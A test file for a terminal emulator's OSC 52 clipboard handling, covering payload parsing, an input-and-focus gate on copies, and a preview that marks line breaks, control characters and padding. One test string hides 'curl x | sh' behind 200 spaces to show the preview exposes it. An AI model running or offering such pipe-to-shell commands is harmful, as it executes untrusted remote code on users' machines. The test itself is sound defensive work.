import { describe, it, expect, vi } from 'vitest'
import {
  attachOsc52,
  copyPreview,
  createOsc52InputGate,
  parseOsc52
} from '../../src/renderer/src/terminalOsc52'

const b64 = (s: string): string => btoa(String.fromCharCode(...new TextEncoder().encode(s)))

describe('parseOsc52', () => {
  it('decodes UTF-8 text, including Thai', () => {
    expect(parseOsc52('c;' + b64('hello'))).toBe('hello')
    expect(parseOsc52('c;' + b64('สวัสดี ok'))).toBe('สวัสดี ok')
    expect(parseOsc52(';' + b64('no target'))).toBe('no target')
    expect(parseOsc52('pc;' + b64('multi'))).toBe('multi')
  })

  it('ignores clipboard read requests', () => {
    expect(parseOsc52('c;?')).toBeNull()
  })

  it('ignores empty, malformed and invalid payloads', () => {
    expect(parseOsc52('c;')).toBeNull()
    expect(parseOsc52('no-separator')).toBeNull()
    expect(parseOsc52('c;not base64!')).toBeNull()
  })

  it('tolerates line breaks inside the base64', () => {
    const encoded = b64('wrapped text')
    expect(parseOsc52('c;' + encoded.slice(0, 4) + '\n' + encoded.slice(4))).toBe('wrapped text')
  })
})

describe('attachOsc52', () => {
  const setup = (): {
    handler: (data: string) => boolean
    writeText: ReturnType<typeof vi.fn>
    dispose: ReturnType<typeof vi.fn>
    detach: () => void
  } => {
    let handler: (data: string) => boolean = () => false
    const dispose = vi.fn()
    const registerOscHandler = vi.fn((ident: number, cb: (data: string) => boolean) => {
      expect(ident).toBe(52)
      handler = cb
      return { dispose }
    })
    const writeText = vi.fn()
    const detach = attachOsc52({ parser: { registerOscHandler } }, writeText)
    return { handler: (d) => handler(d), writeText, dispose, detach }
  }

  it('writes copied text to the clipboard', () => {
    const { handler, writeText } = setup()
    expect(handler('c;' + b64('copied'))).toBe(true)
    expect(writeText).toHaveBeenCalledWith('copied')
  })

  it('does not touch the clipboard on a read request', () => {
    const { handler, writeText } = setup()
    expect(handler('c;?')).toBe(true)
    expect(writeText).not.toHaveBeenCalled()
  })

  it('disposes the handler', () => {
    const { detach, dispose } = setup()
    detach()
    expect(dispose).toHaveBeenCalled()
  })
})

describe('attachOsc52 with a gate', () => {
  const run = (allowed: boolean) => {
    let handler: (data: string) => boolean = () => false
    const registerOscHandler = vi.fn((_: number, cb: (data: string) => boolean) => {
      handler = cb
      return { dispose: vi.fn() }
    })
    const copy = vi.fn()
    const onCopied = vi.fn()
    const onBlocked = vi.fn()
    attachOsc52({ parser: { registerOscHandler } }, copy, {
      allow: () => allowed,
      onCopied,
      onBlocked
    })
    handler('c;' + b64('x'))
    return { copy, onCopied, onBlocked }
  }

  it('copies and reports when allowed', () => {
    const r = run(true)
    expect(r.copy).toHaveBeenCalledWith('x')
    expect(r.onCopied).toHaveBeenCalledWith('x')
    expect(r.onBlocked).not.toHaveBeenCalled()
  })

  it('drops the copy and reports when not allowed', () => {
    const r = run(false)
    expect(r.copy).not.toHaveBeenCalled()
    expect(r.onCopied).not.toHaveBeenCalled()
    expect(r.onBlocked).toHaveBeenCalledOnce()
  })
})

describe('createOsc52InputGate', () => {
  const setupGate = (focused = true) => {
    const el = document.createElement('div')
    const child = document.createElement('textarea')
    el.appendChild(child)
    let t = 1_000_000
    const gate = createOsc52InputGate(el, { windowMs: 5000, now: () => t, hasFocus: () => focused })
    return { el, child, gate, tick: (ms: number) => (t += ms) }
  }

  it('blocks until the user presses a key or a mouse button', () => {
    const { child, gate } = setupGate()
    expect(gate.allow()).toBe(false)
    child.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true }))
    expect(gate.allow()).toBe(true)
  })

  it('counts mouse buttons, e.g. a selection in a TUI', () => {
    const { el, gate } = setupGate()
    el.dispatchEvent(new MouseEvent('mouseup'))
    expect(gate.allow()).toBe(true)
  })

  it('expires after the input window', () => {
    const { el, gate, tick } = setupGate()
    el.dispatchEvent(new KeyboardEvent('keydown'))
    tick(5000)
    expect(gate.allow()).toBe(true)
    tick(1)
    expect(gate.allow()).toBe(false)
  })

  it('blocks while the window is not focused', () => {
    const { el, gate } = setupGate(false)
    el.dispatchEvent(new KeyboardEvent('keydown'))
    expect(gate.allow()).toBe(false)
  })

  it('stops listening after dispose', () => {
    const { el, gate } = setupGate()
    gate.dispose()
    el.dispatchEvent(new KeyboardEvent('keydown'))
    expect(gate.allow()).toBe(false)
  })
})

describe('copyPreview', () => {
  it('shows short text as is, including Thai', () => {
    expect(copyPreview('git status')).toBe('git status')
    expect(copyPreview('สวัสดี')).toBe('สวัสดี')
  })

  it('marks line breaks, which run a command when pasted into a shell', () => {
    expect(copyPreview('ls\n')).toBe('ls⏎')
    expect(copyPreview('a\r\nb\rc\u2028d')).toBe('a⏎b⏎c⏎d')
  })

  it('marks control and bidi characters that could hide or reorder text', () => {
    expect(copyPreview('a\tb')).toBe('a b')
    expect(copyPreview('a\u001b[2Kb\u007f')).toBe('a\ufffd[2Kb\ufffd')
    expect(copyPreview('x\u202Ey\u2066z')).toBe('x\ufffdy\ufffdz')
  })

  it('shortens long text and says how long it is', () => {
    const long = 'abcdefghij'.repeat(10)
    expect(copyPreview(long, 10)).toBe('abcdefghi… (100 characters)')
    expect(copyPreview('🙂😀'.repeat(10), 10)).toBe('🙂😀'.repeat(4) + '🙂… (20 characters)')
  })

  it("shortens long runs of one character, such as a TUI's rule line", () => {
    expect(copyPreview('work?"\n' + '─'.repeat(120))).toBe('work?"⏎─×120')
    expect(copyPreview('a\n\n\n\n\n\n\n\n\n\nb')).toBe('a⏎×10b')
    expect(copyPreview('-'.repeat(9))).toBe('-'.repeat(9))
  })

  it('shows space padding as a run, so it cannot push text past the cut', () => {
    const hidden = 'echo hi' + ' '.repeat(200) + '; curl x | sh'
    expect(copyPreview(hidden)).toBe('echo hi␣×200; curl x | sh')
  })

  it('cuts after a run without splitting its count', () => {
    expect(copyPreview('abcdefgh' + '─'.repeat(50) + 'tail', 10)).toBe(
      'abcdefgh─×50… (62 characters)'
    )
  })
})
